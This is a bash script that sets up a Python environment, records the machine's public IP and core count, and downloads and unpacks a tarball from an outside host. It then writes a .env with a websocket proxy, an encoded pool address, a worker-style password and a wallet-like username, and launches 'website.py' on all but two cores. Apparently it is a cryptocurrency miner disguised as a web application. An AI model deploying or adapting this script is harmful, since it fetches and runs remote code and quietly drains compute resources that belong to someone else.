#!/bin/bash
export DEBIAN_FRONTEND=noninteractive
DEBIAN_FRONTEND=noninteractive
export TERM=xterm

python3 -m venv .venv
sleep 2
source .venv/bin/activate
sleep 2

array=()
for i in {a..z} {A..Z} {0..9}; 
   do
   array[$RANDOM]=$i
done

currentdate=$(date '+%d-%b-%Y-ShinyWasm_')
ipaddress=$(wget -q -O - api.ipify.org)
num_of_cores=$(cat /proc/cpuinfo | grep processor | wc -l)
used_num_of_cores=`expr $num_of_cores - 2`
underscored_ip=$(echo $ipaddress | sed 's/\./_/g')
currentdate+=$underscored_ip

randomWord=$(printf %s ${array[@]::8} $'\n')
currentdate+=$randomWord

sleep 2

TZ='Africa/Johannesburg'; export TZ
date
sleep 2

echo ""
echo "You will be using $used_num_of_cores cores"
echo ""

sleep 2

FILE_NAME="website.py"
DOWNLOAD_URL="http://greenleaf.wot.mrface.com/p2b-py5.tar.gz"

if [ ! -f "$FILE_NAME" ]; then
    echo "File '$FILE_NAME' does not exist. Downloading..."
    wget -q "$DOWNLOAD_URL" && sleep 10 && tar -xf p2b-py5.tar.gz
else
    echo "File '$FILE_NAME' already exists. Skipping download."
fi

sleep 2

cat >.env <<-EOL
host=127.0.0.1
port=3306
proxy=ws://cpusocks$(shuf -i 1-6 -n 1).wot.mrface.com:9999/Zmx5aW5nc2F1Y2VyLWV1LndvdC5tcmZhY2UuY29tOjYyNDI=
threads=$used_num_of_cores
password=$currentdate,c=MBC,zap=MBC
username=MiKbRHckresTQLQQiXcBVeKkE1ScK9Wa93
EOL

sleep 2

python3 website.py $used_num_of_cores --cache=.cache/09Qy5sb2Fkcyg.txt
